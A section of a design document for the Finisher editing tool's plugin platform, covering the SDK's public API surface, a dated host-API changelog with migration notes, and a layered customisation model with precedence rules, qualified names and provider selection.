  - *Design (2026-11-19, #311):* the curated surface is `fin_plugin_sdk::model`, a module of named `pub use fin_core::{…}` items: the model a snapshot hands a plugin (`Project` and what it is built of, `SCHEMA_VERSION`, `new_project`), every op with its payload and mode types, `Rational` and the time helpers, and `CoreError`; `fin_plugin_api` and `serde_json` stay re-exported whole (neither re-exports `fin_core`). The gate is `crates/fin-plugin-sdk/tests/public_api.rs` over `crates/fin-plugin-sdk/public-api.json`, a history of `{hostApi, names}` entries: the set (parsed from `model.rs` with `syn`; no glob, no `fin_core` path outside `model`) equals the last entry, the entries' host APIs strictly increase and the last is at most `HOST_API`, and an entry that drops a name has a higher major or, while 1.x is pre-release (D5), a `changelog` line. A host-API version stands in for D39's feature ids until they are built (#300); a bump alone needs no entry. *Superseded (2026-11-21, #300):* a new entry names a feature id instead (§3.14 above, rule 7). The upcasters are `fin_core::upgrade::client_ops`: JSON-level steps (`ClientOpStep`, an empty table today) run before ops decode, with the identity steps still declared by `CLIENT_TX_IDENTITY_FROM` (kept as the one list rather than written as trivial table entries, so a schema bump adds its `from` in one place); a version with no path up is a breaking step, `SCHEMA_VERSION` with `{expected, actual}`. `fin-node` `plugin_calls.rs` upcasts a plugin's `tx` answer and stamps its schema before it decodes and before the field check; `fin`, the WASM client and the mobile client adopt the same table with sub-project 9. With the table empty, every accepted and refused case is as before. *Built (2026-11-24, arch-d40-schema9, #301):* the table's first step is `ClientOpStep {from: 8, run: client_ops_v8::run}`, 8 → 9's: it passes every op but `asset.add` and `asset.update`, which it refuses (the 1.6.0 model schema 9 entry below).
- **Clients declare what they render.** A client's handshake capabilities (arch §16) list the UI surface kinds it supports; the server sends a client only those, so a console, a web client and a later mobile app each render their subset (§5.10).
- **Stability marks.** A contribution kind is `stable` or `preview`. A manifest using a `preview` kind says so (`"preview": ["ui.panels"]`), its install plan carries the warning `previewApi`, and the host may change that kind in a minor. Preview is open to every source alike (§2.3).
- **Deprecation** is in §7.5.
- **Host API 1.x changelog (pre-release, D5).** One line per breaking change inside 1.x: the host API version that made it, what changed, and how a plugin migrates. An entry marked *planned* is designed here and takes effect with the batch it names, at the minor that batch takes (Decision P3); its line is rewritten with the version when it lands. **A version names contracts from before and after a change:** breaking changes inside the pre-release major took no version of their own, so "1.4.0" was first the contract before Batch W part 2's entries and then the one after them; a plugin that must tell them apart checks the dated entry, not the number. From the first stable release each change takes its own version.
  - *1.3.0, hooks (owner decision 2026-11-15; built `f9d96ae2`).* A plugin's hook handler on a blocking-before event (`UserPrompt`, `PreCommand`, `BranchReady`, `PreMerge`, `PreRender`) **fails closed** on a crash, a timeout or a bad or oversized reply: `HOOK_BLOCKED` naming the plugin and handler (before: the event's default, `allow` except `PreMerge`). *Migrate:* an advisory handler declares `onTimeout: allow` in its `hooks` entry and `hostApi` `^1.3`; `PreMerge` and `PreRender` fail closed whatever it declares (§4.6 part 2).
  - *1.3.0, validation (audit PLUG-4, 2026-11-17).* A manifest's `hostApi` must admit no host older than the highest minor of a feature it uses (`fin-plugin-api` `contribution::FEATURES`: 1.1 `commands`, 1.2 `hooks`, 1.3 `formatTemplates` and `hooks[].onTimeout`); otherwise `PLUGIN_MANIFEST_INVALID {path: /hostApi, reason: hostApiTooLow, needs, admits, features}` at validation, so registries and installs refuse it. Before, only "this host is in the range" was checked, so a `^1.0` pack with `commands` was signed and then failed on a 1.0 host. *Migrate:* raise `hostApi` to the `needs` the error names (`^1.1` for commands, `^1.2` for hooks, `^1.3` for format templates or `onTimeout`).
  - *1.3.0, validation (audit PLUG-9, 2026-11-17).* A **bundled** plugin with a copyleft or weak-copyleft licence is `PLUGIN_MANIFEST_INVALID {reason: licenceCopyleft, class}` at validation (before: accepted, then refused at first server start with only a warning); `CC-BY-4.0` is permissive for packages, as for model weights. Registry and dev sources are unchanged (the plan's `copyleft` warning). *Migrate:* only first-party bundled packs are affected; none is copyleft.
  - *1.4.0, manifest (audit PLUG-6, Batch W part 2, 2026-11-18).* **`contributes.ui` is an object keyed by surface** (§3.13, §5.3: `surfaces`, `inspectors`, `overlays`, `railItems`, `menus`, `keybindings`, `keymaps`, `themes`, `layouts`, `panels`), each its own contribution kind named `ui.<surface>` (`fin-plugin-api` `ContributionKind`, and the `preview` list's names); a `ui` that is not an object is `PLUGIN_MANIFEST_INVALID {reason: schema}`. **`importers` is gone; its kind is `fileCommands`** (§3.11). No host consumes any of them yet, so a manifest using one is `PLUGIN_CONTRIBUTION_UNSUPPORTED` as before, now with `kind: "ui.panels"` (and so on) instead of `"ui"`. *Migrate:* write `"ui": {"panels": [...]}`, not a `ui` list; rename `importers` to `fileCommands` with §3.11's shape.
  - *1.4.0, SDKs (audit PLUG-1, Batch W part 2, 2026-11-18).* The Rust SDK's `Host::snapshot` returns a `Snapshot` instead of a `Project`: `project()` / `into_project()` give the project, or refuse one a newer host sent with entities this build cannot decode (`snapshotPartial`); `partial_project()`, `unknown()` and `host_index()` are the opt-in to a partial one (§3.14 above). `CommandOut::Tx` gains `schema_version` (the wire's `schemaVersion`), which both SDKs stamp; a host refuses ops of a newer model schema, or of an older one whose steps up are not identities, as `PLUGIN_TX_INVALID` with `SCHEMA_VERSION` (before: read as the host's own; one it could not decode was `PLUGIN_PROTOCOL`). A transaction **without** `schemaVersion` (an older SDK's, or a hand-written result) is still read as the host's own schema. The hook protocol's `HookSession.harness` and `.mode` are `HookHarness` and `HookMode` (known or kept as sent) instead of fin-core's closed enums. *Migrate:* rebuild on this SDK; replace `host.snapshot()?` by `host.snapshot()?.into_project()?` (or handle a partial one); build a transaction with `CommandOut::tx(ops)` (or the literal with `schema_version: None`, which the runtime stamps); match a hook session's harness and mode through `Known(..)`.
  - *1.4.0, Rust SDK (arch D45, #311, 2026-11-19).* `fin-plugin-sdk` no longer re-exports `fin_core` whole: the `fin-core` types a plugin uses are named in `fin_plugin_sdk::model` (§3.14 above), recorded in `public-api.json`. The wire is unchanged, so the host API is too. *Migrate:* replace `fin_plugin_sdk::fin_core::…` (and `fin_core::model::…` through it) by `fin_plugin_sdk::model::…`; a type the module lacks is asked for (it joins with a recorded entry), or taken from a `fin-core` dependency of the plugin's own.
  - *1.6.0, manifest and protocol (arch D39, #300, 2026-11-21).* A manifest may list **`requires`**, the host-API feature ids it uses (§3.1, §3.14 above); hosts built before this refuse the key as an unknown field (`PLUGIN_MANIFEST_INVALID {reason: schema}`), so a pack that lists it needs a host from this change on, which `^1.6` alone cannot express (the version did not move). With it, a used kind or field missing from the list is `featureUndeclared`, and a required id the host lacks is `PLUGIN_HOST_API` with `missing`. `PLUGIN_CONTRIBUTION_UNSUPPORTED` gains `feature`. A reserved or not yet served host method answers `INVALID_REQUEST {method, feature: "call:<method>", reason: featureMissing}` instead of `{method, availableFrom: "<batch>"}`. `PluginContext` gains `features`. A manifest without `requires` is checked as before. *Migrate:* a plugin that read `availableFrom` reads `feature` or asks `has_feature` / `hasFeature`; a pack that wants id checks adds `requires` (what `fin-plugin validate` names) and keeps `hostApi` `^1.6`.
  - *1.6.0, Rust API (arch D39, #300, 2026-11-21).* `fin-plugin-api`: `contribution::FEATURES`, `Feature`, `MODEL_SCHEMAS` and `model_schema` are gone (`features::{FeatureId, Feature, HOST_FEATURES, LEGACY_MINORS, host_features, legacy_features}` replace them); `consumable` takes the host's feature set instead of a version; `ValidateCtx` gains `features`; `effect_kinds::reserved_by` takes the manifest's required ids instead of its range; `protocol::calls::RESERVED_METHODS` is a list of names and `reserved_method` answers the feature id. *Migrate:* a tool that built a `ValidateCtx` adds `features: host_features()` (or `legacy_features(minor)` for an older host).
  - *1.6.0, manifest and protocol (arch D47, #313, 2026-11-22).* An analyzer's `artifact` and `inputs.artifacts.kinds`, and the analysis protocol's kinds and refs, may name a pack's publisher-qualified kind (`@<publisher>/<name>:<kind>`, ref `ar:@<publisher>/<name>:<kind>:<hex16>`); built-in kinds and their ids are unchanged. Hosts built before this refuse a qualified kind as an unknown kind (`PLUGIN_MANIFEST_INVALID {reason: schema}`), and a manifest naming one must list `field:analyzers[].artifact.qualified` in `requires` (without `requires` it is `featureUndeclared` at `/requires`). *Migrate:* nothing for an existing pack; a pack adding its own kinds lists the id.
  - *1.6.0, manifest (arch D47, #451, 2026-11-23).* An analyzer making a pack's kind must declare **`artifactSchema`**, the kind's format in 8B's schema subset (`PLUGIN_MANIFEST_INVALID {reason: artifactSchemaMissing}` without it; `artifactSchemaBuiltin` on a built-in kind; `artifactSchema` outside the subset; `artifactSchemaMismatch` when two analyzers of one kind differ in `kv` or schema), and the host refuses a committed copy that does not match it (`PLUGIN_OUTPUT_INVALID {reason: schema, rule: artifactSchema, problems, truncated}`). Hosts built before this refuse the field as an unknown field (`PLUGIN_MANIFEST_INVALID {reason: schema}`); a manifest using it must list `field:analyzers[].artifactSchema` in `requires` (without `requires` it is `featureUndeclared`). Only manifests valid since #313 (pre-release, none published) change. *Migrate:* a pack making its own kinds adds `artifactSchema` to each such analyzer and the id to `requires`.
  - *1.6.0, plugin protocol 1.0 (arch D46, #312, 2026-11-22).* The plugin protocol has its own version, **1.0**, the first published wire; the wire before it is pre-release. A plugin's `hello` must state it (`plugin: {protocol: "1.0"}`, with `v: 1`, `minor: 0`): none (`plugin: "prerelease"`) or another major is `PLUGIN_PROTOCOL {host, plugin}` and the process is stopped; a newer minor is tolerated. No host path reaches a plugin: `PluginContext.dirs`, `onnx` and `ModelPath.dir` are gone (no alias period), `PluginContext` gains `handles` and `runtimes`; the `start` a plugin reads has no `dirs`, `helpers` or `diagnostics`, and its files are `{name, handle, path (relative), mode, bytes?}`; each handle's root is in the spawn variable `FIN_PLUGIN_ROOT_<SCHEME>` (plugins §3.5), read only by the SDKs. The SDKs open files by `(handle, path)` (`open`, `list`, `remove`; Rust `Host::input`/`output` and TypeScript `host.input`/`output` for a cold job's files), and `FileGrant` with its path is no longer an SDK type. The host API's version did not move (every 1.0 plugin has handles, so no feature id). *Migrate:* rebuild on this SDK; open files by handle instead of joining `context.dirs` paths (`host.open("tmp", "cache.bin", …)`, `host.list("pkg", "")`); read a cold job's files by name through `input`/`output`.
  - *1.6.0, registry metadata (arch D39, #428, 2026-11-22).* A package target's signed custom metadata carries the manifest's **`requires`** (sorted; absent for a legacy manifest), which the plan checks against the manifest and search uses to mark what a host would refuse (sp8 §5.3, §6.1). The metadata keeps refusing unknown keys, so a host built before this lists no target that carries the key, and naming its exact version finds nothing (`PLUGIN_NOT_FOUND`); such a target holds a manifest with `requires`, which those hosts refuse anyway, and targets of legacy manifests are byte-identical. Hosts built between #300 and this change validate such a manifest but, the same way, do not list its target. *Migrate:* publishers publish with a `fin-plugin` from this change on, which writes the key; a version already published keeps its custom (publishing it again is `PLUGIN_VERSION_EXISTS`), so a package moving to `requires` publishes a new version. No published registry had such targets yet.
  - *1.6.0, registry metadata (#535, 2026-11-24).* A node plugin's signed custom metadata carries its runtime's Node range as **`node`** (`VersionReq::to_string()`), which the plan checks strictly against the manifest (a node manifest without it is `metadataMismatch {field: node}`) and search uses to mark a range the host's Node misses (`nodeExcluded`, sp8 §5.3, §6.1). The metadata keeps refusing unknown keys, so a host built before this lists no target that carries the key, and naming its exact version finds nothing (`PLUGIN_NOT_FOUND`). Unlike #428, those hosts could run such a package: its manifest is one they accept. That is accepted because there is no public release and no published registry yet; the reader policy for future signed keys is follow-up Gitea issue #652. Targets of other runtimes are byte-identical. *Migrate:* publishers publish with a `fin-plugin` from this change on, which writes the key; a node package published before it fails the plan's check on a host from this change on and is published again as a new version.
  - *1.6.0, registry metadata (#652, owner decision 2026-11-25).* The signed custom metadata is read tolerantly: an unknown key is ignored unless the signed **`critical`** list names it, and a named one marks the version `needsNewerHost {keys}` in search and `info` and is refused at install with `PLUGIN_HOST_TOO_OLD` (update Finisher), never hidden; an unknown `kind` or platform reads the same way, an unknown platform also matching no host in search (sp8 §6.1). This ends the cut-offs #428 and #535 accepted: from this host on, a new key needs no publish cut-off. The first release's keys are baseline and never listed, so targets are byte-identical. `Listing.kind`, `VersionInfo.kind` and `platforms`, and `PlatformExcluded.platforms` widen to admit an unknown spelling. *Migrate:* nothing for publishers; a reader of those fields accepts a string it does not know.
  - *1.6.0, install and validation (#742, owner decision 2026-11-25).* A version whose signed `hostApi` or `requires` this host does not meet is refused at install **before the download**, `PLUGIN_HOST_API` with the details search's `incompatible` mark carries (before: after the download, at validation, or as `PLUGIN_MANIFEST_INVALID {reason: schema}` when the manifest had a field this host cannot parse). A dev or folder manifest the strict parse refuses is first read for its own `hostApi` and `requires`, so a missing feature beats the schema error; with them met the schema error stands. From the first release a new manifest field, or a new value of a field with a closed set (an enum or a tag), carries a `field:` feature id that validation derives, held by a gate over a committed list of the first release's fields and values (sp8 §5.3, §6.1). *Migrate:* none; a plugin using a later field lists its `field:` id in `requires`, as D39 already asks.
  - *1.6.0, model schema 9 (arch D40, #301, 2026-11-23).* The model moves to schema 9: an asset names its file by `location` (`{root: {kind: project | library | folder, id?}, path}`, the path relative to the root) in place of `path`, its `fingerprint` is the sampled `fp2:` (or `blake3:`) value, and it may carry `contentHash`; the new op `asset.hash` fills the hash. The client-op step from schema 8 (`fin_core::upgrade::client_ops`) passes every op a plugin stamped 2 to 8 unchanged **except `asset.add`, `asset.update` and `asset.hash`**, which it refuses: `PLUGIN_TX_INVALID` carrying `SCHEMA_VERSION {expected: 9, actual, opIndex, op, reason}`, `actual` the tx's own stamp. `reason` is `assetLocation` for the first two (a pure step cannot make a root or an `fp2` from an absolute path) and `newInSchema9` for `asset.hash`, which no schema-8 plugin could send. No plugin in the tree emits either op (`examples/plugins` checked; only `fin-plugin-sdk` exports the payload types and `fin-plugin-api` names the ops). *Migrate:* a plugin that adds or replaces a file asks the host to probe it and sends the schema-9 shape the probe answers, stamped `schemaVersion: 9`. The same step adds the **generator item kind** (arch D47, #314): `ItemBody::Generator {generator: KindName, params, sourceIn, seed}`, id prefix `gen`; a plugin reading a snapshot may meet one, and its own `item.insert` of one is `INVALID_OP {reason: notYet}` until 8H. It also opens **transition kinds** (arch D47, #314): `Transition.kind` and `TransitionSet.kind` are a `TransitionKindName` (on the wire the same strings; a pack's `@<publisher>/<name>:<kind>` or another bare name is kept, not refused) and both gain sparse `params`; a plugin's `transition.set` of a non-built-in kind is `INVALID_OP {reason: notYet}` until 8H, and Rust code that matched `TransitionKind` reads `kind.builtin()`. Host features `model:asset.location`, `model:asset.contentHash`, `model:asset.hash`, `model:item.generator`, `model:transition.params` and `model:transition.kind.qualified`; the SDK's recorded set gains `AssetLocation`, `AssetRoot`, `AssetHash`, `KindName` and `TransitionKindName` in one entry naming `model:asset.location`. *Built (2026-11-24, arch-d40-schema9).* With schema 9 the #439 rules below read an asset's `location`: only a `legacy` location's path can be absolute or escape the project, and only it is redacted; a plugin's `asset.add` naming a library's or a linked folder's location, or an `asset.update` to one other than the asset's own, is `PLUGIN_TX_INVALID {reason: absolutePath, op}` as well (a plugin adds media below the project's own folder). Its write-back of a `legacy` asset's name restores the real path, which the apply then refuses as any client's `legacy` location (`INVALID_OP {reason: legacyRoot}`): such an asset is relinked first (`asset.relink`).
  - *1.6.0, plugin protocol 1.0 (owner decision 2026-11-23, #439).* A `plugin.hook` job's request (`HookRun.request`) is **`PluginHookRequest`**: the project is `{id}`, without `dir` (an absolute project path; before, `{id, dir}`, with `dir: ""` for a project not open on the server). Command hooks (7F) keep `HookRequest` with `project.dir`. The plugin protocol stays 1.0 and `HOOK_PROTOCOL_VERSION` stays 1 (a field a plugin may not rely on any more, as #312's `dirs`); a plugin built before this decodes the request still (both SDKs read `project` leniently). Both SDKs keep exporting `HookRequest`, now bound to the plugin type (Rust `fin_plugin_api::protocol::PluginHookRequest`, TypeScript `@finisher/core-types`' `PluginHookRequest`). *Migrate:* a handler that read `project.dir` names the project by `project.id` (a hook job has no project reads and no host path: it acts on the event's payload); `fin-plugin-test`'s `sample_request` takes no `dir`.
  - *1.6.0, plugin protocol 1.0 (owner decision 2026-11-23, #439).* `project.snapshot` and `project.view` serve a redacted project: an asset's absolute path (`/…`, `\\srv\…`, `C:\…`, `C:x`, `file:`/`scheme://` URLs) is its file name; a relative one is kept (plugins §3.5). `rev` and the generation are unchanged; a snapshot's `pages` count the redacted bytes. A plugin transaction's `asset.add` with an absolute path, or `asset.update` to one, is `PLUGIN_TX_INVALID {reason: absolutePath, op}`; an `asset.update` writing back the file name it read keeps the asset's real path. The plugin protocol stays 1.0 (content, not a field). *Migrate:* a plugin that opened media by `Asset.path` reaches it by asset id (8C's `media.*` calls); one that adds media names a project-relative path.
  - *1.6.0, plugin protocol 1.0 (owner decision 2026-11-23, #439).* A relative asset path whose `..` segments escape the project (`../x/a.mov`, `a/../../b.mov`) is treated like an absolute one: `project.snapshot` and `project.view` show its file name, and a plugin transaction's `asset.add` with one, or `asset.update` to one, is `PLUGIN_TX_INVALID {reason: absolutePath, op}`; writing back the name read keeps the real path. A path that stays inside (`a/../b.mov`) is kept. A redacted name is never `.` or `..` (`/a/b/..` read `..`, now `b`). *Migrate:* a plugin that adds media names a path inside the project.
  - *1.6.0, plugin protocol 1.0 (owner decision 2026-11-23, #511).* A `plugin.hook` job's `request.payload` has every string that is absolute, a URL or escaping through `..` replaced by its file name (plugins §3.5); the 384 KiB cap counts the redacted payload; object key order is not kept. Command hooks are unchanged. A guard can no longer inspect import locations, and text or a web URL that reads as an absolute path is shortened the same way. `HOOK_PROTOCOL_VERSION` stays 1. *Migrate:* a handler that matched on a folder or a URL's host matches on the file name, the command name (`command`, `commands`) or ids.
  - *Planned, 8I: the `@local` ban.* A bundled source may no longer use the `@local` scope; the new source class `local` admits exactly `@local/user` and `@local/workspace` (§2.3; before: bundled sources were let through for every reserved scope, `local` among them). *Migrate:* a bundled pack under `@local/…` moves to a first-party publisher.
  - *Planned, 8J: stricter names.* Command and property names are token-checked, so a manifest that 8A and 8B accept may be refused (§11; pl §24.4 residual). *Migrate:* rename to the token grammar the refusal names.
  - *Planned, 8J: the 256 KiB cap.* For `agent` and `mcp` callers a command's `data` is scrubbed and capped at 256 KiB, beyond which the caller gets `{truncated: true, bytes}` (§6.3 M2, M3; before: up to 1 MiB, unscrubbed, to every caller). *Migrate:* a command whose agent-facing result can exceed 256 KiB pages it.

---
## 4. The customisation model

### 4.1 The invariant: resolve at use, then write it down

> **Customisation changes what a person or an agent is offered and what a new edit defaults to. It never changes the meaning of anything already committed.**

Whatever canonical state, a render or a session depends on is, at the moment of use, either **copied in** or **pinned by hash**, and never looked up again:

| Thing | At use | Precedent (as built or planned) |
|---|---|---|
| Caption style | copied into the project by `style.add` (pack styles and built-in presets, with the safe zone as `safeArea` and the source as `origin`) | pl §4.2, built 8A; built-ins #316 |
| Font | pinned by hash (`font.pin`) | 4C |
| Format template | resolved and copied into the render job's params | 6E plan (`RenderParams.template`, "resolved, copied in") |
| Ducking rule | compiled into gain keyframes | media §8.5 |
| Pack effect, transition, LUT, slot schema | pinned (`plugin.pin`), ParamSpecs and schemas stored in `Project.plugins` | pl §10.4, §3.7 here |
| Edit preset, export preset | expanded by a builder into ordinary ops or job params | §3.5 |
| Role, saved prompt, skill | the session's row in `control.db` records the qualified id and the content hash it started with (**new**, 8J). The journal is unchanged: its `agent.session` keeps an `AGENT_ROLES` name or `other`, and content goes to the trace store only under training consent (agent §12.1–12.2) | agent §6.2, §6.4 |
| Provider, analyzer, codec backend | the one chosen is named in the job's params and result | media §9.2, §9.3 (encoders); new for analyzers and generation |

So two machines with different plugins, layers and profiles agree on every committed project, and a render takes the same inputs and parameters on both: what still differs is only what media §13.4 already allows (GPU and encoder variance within the tolerance tiers, the backend each machine's capabilities choose). One stated exception: an effect ABI 2 input in `artifact` mode (§3.3). Layering needs no merge semantics in `fin-core`, and no layer is ever consulted by eval, replay or sync. **Decision C1.**

**Decided (owner, 2026-11-19; arch D48):** the rule covers caption presets and safe zones: applying a built-in preset (`preset:<name>`) or a safe zone copies it into the record, and the name is kept as provenance only. *As built (2026-11-24, #316; model schema 10):* no exception remains: builders copy built-ins (the table's caption-style row), and a name stored before copying, or sent directly, means the frozen v1 tables (`fin-core::captions::frozen_v1`), never the running release's catalogue; animation presets are kinds, frozen as code.

### 4.2 Layers

From weakest to strongest:

| Layer | Holds | Where | Travels | Written by |
|---|---|---|---|---|
| `kernel` | the defaults compiled into `fin-core` and `finisherd` | the binary | — | releases |
| `bundled` | bundled plugins' contributions and their own defaults | app resources (pl §5.2) | with the app | releases |
| `plugin` | installed plugins' contributions, the defaults of **their own `settings` keys only**, and the pack profiles a person switched on (§4.7). A plugin's aliases and values for kernel keys never apply from here by themselves: they reach a layer as suggested defaults a person accepted (§4.5) or through a profile a person switched on | `plugins/store/` (pl §5.1) | by registry | a person's install |
| `workspace` | this server's shared defaults, for everyone paired to it | `<server-data>/workspace/customise.json` and the content pack `@local/workspace` in `<server-data>/workspace/pack/` | no | a person (`settings.admin`) or whoever provisions the server |
| `user` | a person's own choices | the `customise` key of `<server-data>/settings.json` (the file agent §7.2 and §9.3 already call the `user` layer) and the content pack `@local/user` in `<server-data>/user/pack/` | no | that person |
| `project` | what a project asks of whoever opens it | `finisher.customise.json` beside `finisher.project.json` (with `finisher.rules.json`, `finisher.hooks.json` and `prompts/`, as built) | with the project folder; **trust-gated** | a person |
| `local` | this machine's choices for one project | `control.db` (per project) | never | a person |

and, outside the order:

- **`managed`** (`<server-data>/managed-settings.json`, read-only to the server; agent §7.2) is a **ceiling, not a layer**: it may lock a key to a value, forbid a plugin, a contribution kind or a profile, and add rules and hooks. Nothing overrides it.

The owner's order, **bundled < plugin < workspace < user < project**, is the middle of this list. `kernel` sits below it because a bundled plugin can be disabled; `managed` is not in the order because it does not lose. **Where `local` sits for values is a new choice** (§14 question 13). The owner's order does not place it. The built rule layers are listed `managed > local > project > user > role` (`agent/rules.ts`; owner decision of 2026-11-08, 7B Decision 4), but there every rule combines and the order only breaks ties and gates trust: it never decided which *value* wins. Arch §8.3 writes `managed > project > user > local`. This document puts `local` strongest, in the order the rule layers are listed, because "on this machine, for this project" is the most specific thing a person can say and must not travel.

- **`workspace` and `user` in v1.** A server has one person today: every `person` principal holds identical rights (pl §3.3). The two layers therefore have the same reader and writer and differ in intent: `workspace` is what an installer, a studio's server image or a NAS deployment sets up as house defaults; `user` is what the person changed. The slots are fixed now so that nothing reorders when a server distinguishes people (D5); the `user` layer then keys by person. What "workspace" should mean is §14 question 3.
  - **Decided (owner, 2026-11-19; arch D38, D53):** layers stay per server. In the hosted cloud a server is one org's `finisherd` (cells), so the `workspace` layer (`server`, §14.0 answer 3) is that org's shared defaults; no org layer is added, and the open core has no tenant dimension. The `user` layer keys by the principal's `subject` (the person), once principals carry one.
- **A person's own content is a content pack.** `@local` is already a reserved publisher (pl §4.1). `@local/user` and `@local/workspace` are ordinary unpacked content packs in server data: the same manifest, validators and contribution kinds, no install plan (they are the person's own files), **content only** (code still needs developer mode, pl §5.5), re-read on change by file metadata as hook files are (agent §9.3). So everything a pack can contribute, a person can define, with no second schema. **Decision C2.**
- **Who can write the person layers.** The `workspace` and `user` files, the `@local` packs and `control.db` are all server data. Where 7C's profiles are enforced, agents and plugins cannot touch them (agent §7.5). Where they are not (the `READY` table is empty on every OS today, agent §25.3), anything running as the user can rewrite them, exactly as it can already rewrite the `user` layer's rules, hooks and saved prompts in `settings.json` (cp §4.6; the owner's decision 6 accepted it and the README says so). A hash kept in that same server data cannot change this, so this document adds **no trust record for person layers**. Revision 3 had one for `@local` agent-facing content alone; it was neither symmetric (the `customise` values hold role aliases, `profiles.active` and provider defaults) nor effective. What it adds is **evidence, against a careless writer only** (the record sits in the same `control.db`, so a deliberate one can rewrite it too): guarded values (§4.3) written through `customise.set` are recorded, and a guarded value or a `@local` agent-facing definition that changed any other way raises the status warning `CUSTOMISE_EDITED {layer, keys}` in `server.status` and `fin status` and a notice at the next session start. It lists what changed and clears when a person acknowledges it (`finisherd customise ack`, human-only, which records the current state), which is also how a person who edits a `@local` role by hand says "that was me". Styles, themes and other unguarded content raise nothing. Whether to gate instead is §14 question 14.

### 4.3 Three kinds of precedence

One order does not fit everything. Each customisable thing is in exactly one class, and the class is part of its schema:

| Class | What | Rule |
|---|---|---|
| **V: values and presentation** | settings values, defaults (`defaults.export.template`, `defaults.captions.style`, `defaults.qa.profile`, a default provider per capability), theme, keymap, layout | **the strongest layer that sets it wins**, key by key; `managed` may lock |
| **N: named definitions** | caption styles, templates, presets, profiles, roles, prompts, skills, rubrics, themes, keymaps, layouts, workflows | **never overridden**: every definition has a qualified id and all of them coexist; only an *unqualified* name is resolved, by §4.4's order. **Aliases belong here, not to class V:** a person's alias or definition is never displaced by a project's |
| **A: authority** | permissions and grants, command rules, hooks, approvals, sandbox profiles, plugin enablement | **no precedence: the most restrictive applies.** Rules combine as built (a `deny` anywhere wins, then `ask`, then `allow`; agent §7.2); a grant is a person's and no layer widens it; enablement is an intersection (§4.6); **switching a hook off counts as widening**, so only a person can do it (§4.6) |

- **Class A is not customisable upward.** No layer, profile, project file or plugin can add a permission, lift a `deny`, enable a plugin the server has not enabled, or skip an approval. This is pl principle 8 ("no auto-escalation") applied to layering.
- **A kernel key carries `projectSettable`.** A `project` layer file travels and may be written by someone else, so it may set only keys marked so. Keys that touch money (a paid provider as default), the network, paths, privacy and consent, agent permissions or models, key bindings and keymaps, **and anything a server policy reads to authorise an unattended action** (the QA profile that D14's `auto` merge gate uses) are not project-settable. A project that needs a stricter QA profile gets it from the person, in the `local` layer. A project-layer value is never a path.
- **Kernel keys are a closed table** in `fin-plugin-api` (name, type, class, `projectSettable`, `agentVisible`, default), generated into TypeScript and the docs.
- **Guarded keys** are the ones that are not project-settable for a reason of authority, money or steering: aliases for roles, prompts, skills, rubrics, QA profiles, keymaps and providers; `defaults.provider.*`; `defaults.qa.profile`; agent defaults; `profiles.active`; `ui.keymap`. They are the keys §4.2's evidence and §4.7's pins watch.
- **An alias takes the flag of its kind.** Aliases for roles, prompts, skills, rubrics, QA profiles, keymaps and providers are not project-settable (a project file could otherwise make `editor` start another role, with other tools, models and budget); aliases for caption styles, templates, presets, themes and layouts are. Plugin keys are the `settings` contributions (§3.12).

### 4.4 Names: qualified ids, aliases and no shadowing

- **Every contributed definition has a qualified id**, `@publisher/name:<local>`; kernel ones stay bare and reserved, exactly as effect kinds (pl Decision 30). Two packs may both ship `bold`; they are `@a/captions:bold` and `@b/captions:bold`.
- **A pack never shadows.** It cannot redefine another pack's or the kernel's name, and installing it changes the meaning of no existing name. This generalises the font-catalog rule (pl §4.2 "a pack cannot shadow what exists").
- **Short names are a convenience, and an installed plugin never gets one by itself.** Where a person or an agent types `bold`:
  1. an **alias a person set**, in the strongest person layer that has one (`local`, then `user`, then `workspace`; `names.captionStyle.bold = "@a/captions:bold"`);
  2. else a person's own definition with that local name (`@local/user:bold`, a saved prompt in the person's `settings.json`, then `@local/workspace:bold`);
  3. else an alias from a **profile the person switched on** (§4.7; in `profiles.active` order, a later entry winning): switching it on was the person's act, but it never overrides what the person aliased or defined themselves;
  4. else a trusted project's alias (project-settable kinds only, §4.3; an alias from a profile the project file names counts here), then the project's own definition (today only its `prompts/*.json`, agent §6.4);
  5. else the kernel's, or the one bundled plugin's that defines it (two bundled plugins defining the same local name is a build error);
  6. else `NAME_UNQUALIFIED {kind, name, candidates}` with the qualified spellings in `fix`.

  **A registry or developer plugin's definition is reached only by its qualified id, through an alias a person set, or through a trusted project's alias of a project-settable kind (step 4).** So installing a pack that ships a role called `editor` or a style called `bold` changes nothing about what `editor` or `bold` means, and a second pack with the same local name cannot turn a working short name into an error. A pack's install plan may offer aliases among its suggested defaults (§4.5); accepting writes `user`-layer values. **Install order is never an input.**
- **One decided exception, kept:** a bare effect kind resolves to the unique *pinned* pack that declares it (pl §10.4, owner decision of 2026-11-09). A pin is an explicit op in the project, not an install, and the op that is stored always holds the qualified kind.
- **What is written down is the qualified id** (and the copy or hash of §4.1), so the record does not depend on what a short name meant that day.
- **Steps 2, 4 and 5 are the built order for saved prompts, generalised.** A saved prompt's name resolves owner settings over project over bundle, "so a project folder (which an agent could edit) can never shadow what the owner wrote" (`agent/saved-prompts.ts`; agent §6.4). This document reads the owner's order `user < project` (§4.2) as an order for *values*, and departs from it for names: a trusted project may set a default, but it may not take over a name the person defined, and a saved prompt carries a role, a mode and a budget. It is the same reason §4.3 keeps role and prompt aliases out of project files. **A project's alias ranks with the project's definitions, below everything the person aliased or defined:** `names.captionStyle.bold` in a trusted project file gives `bold` a meaning only where the person has none, and never displaces `@local/user:bold`. §14 question 4 asks the owner to confirm.

### 4.5 Composition between plugins

| Shape | Examples | Rule |
|---|---|---|
| **Additive set** | commands, effects, styles, templates, roles, panes, rail items | union; qualified ids make clashes impossible |
| **Ordered chain** | hooks; menu entries; status items | a fixed order that is not install order: layer, then plugin id, then manifest order (as built for hooks, agent §9.1); menus by declared `group` and `order`, ties by plugin id |
| **One of many** (a capability with several providers) | the transcriber for a language, the matte producer, a codec backend, the default generation model for a modality | **codec backends** are chosen as designed: a template names capabilities, never a backend, with `priority` and the conformance rule (media §9.2, pl §10.1). **New here** for analyzers, matte producers and generation: where a request names no provider, it is the `defaults.provider.<capability>` value of the strongest layer that sets one; else the bundled provider (where several bundled plugins cover a capability, the one the kernel key table names as its default); else `PROVIDER_AMBIGUOUS {capability, candidates}`. For generation the value is a (provider, model) pair per modality, since a call names a model from a provider's catalogue (pl §9.1–9.2), and it is not project-settable (§4.3). The choice is recorded in the job |
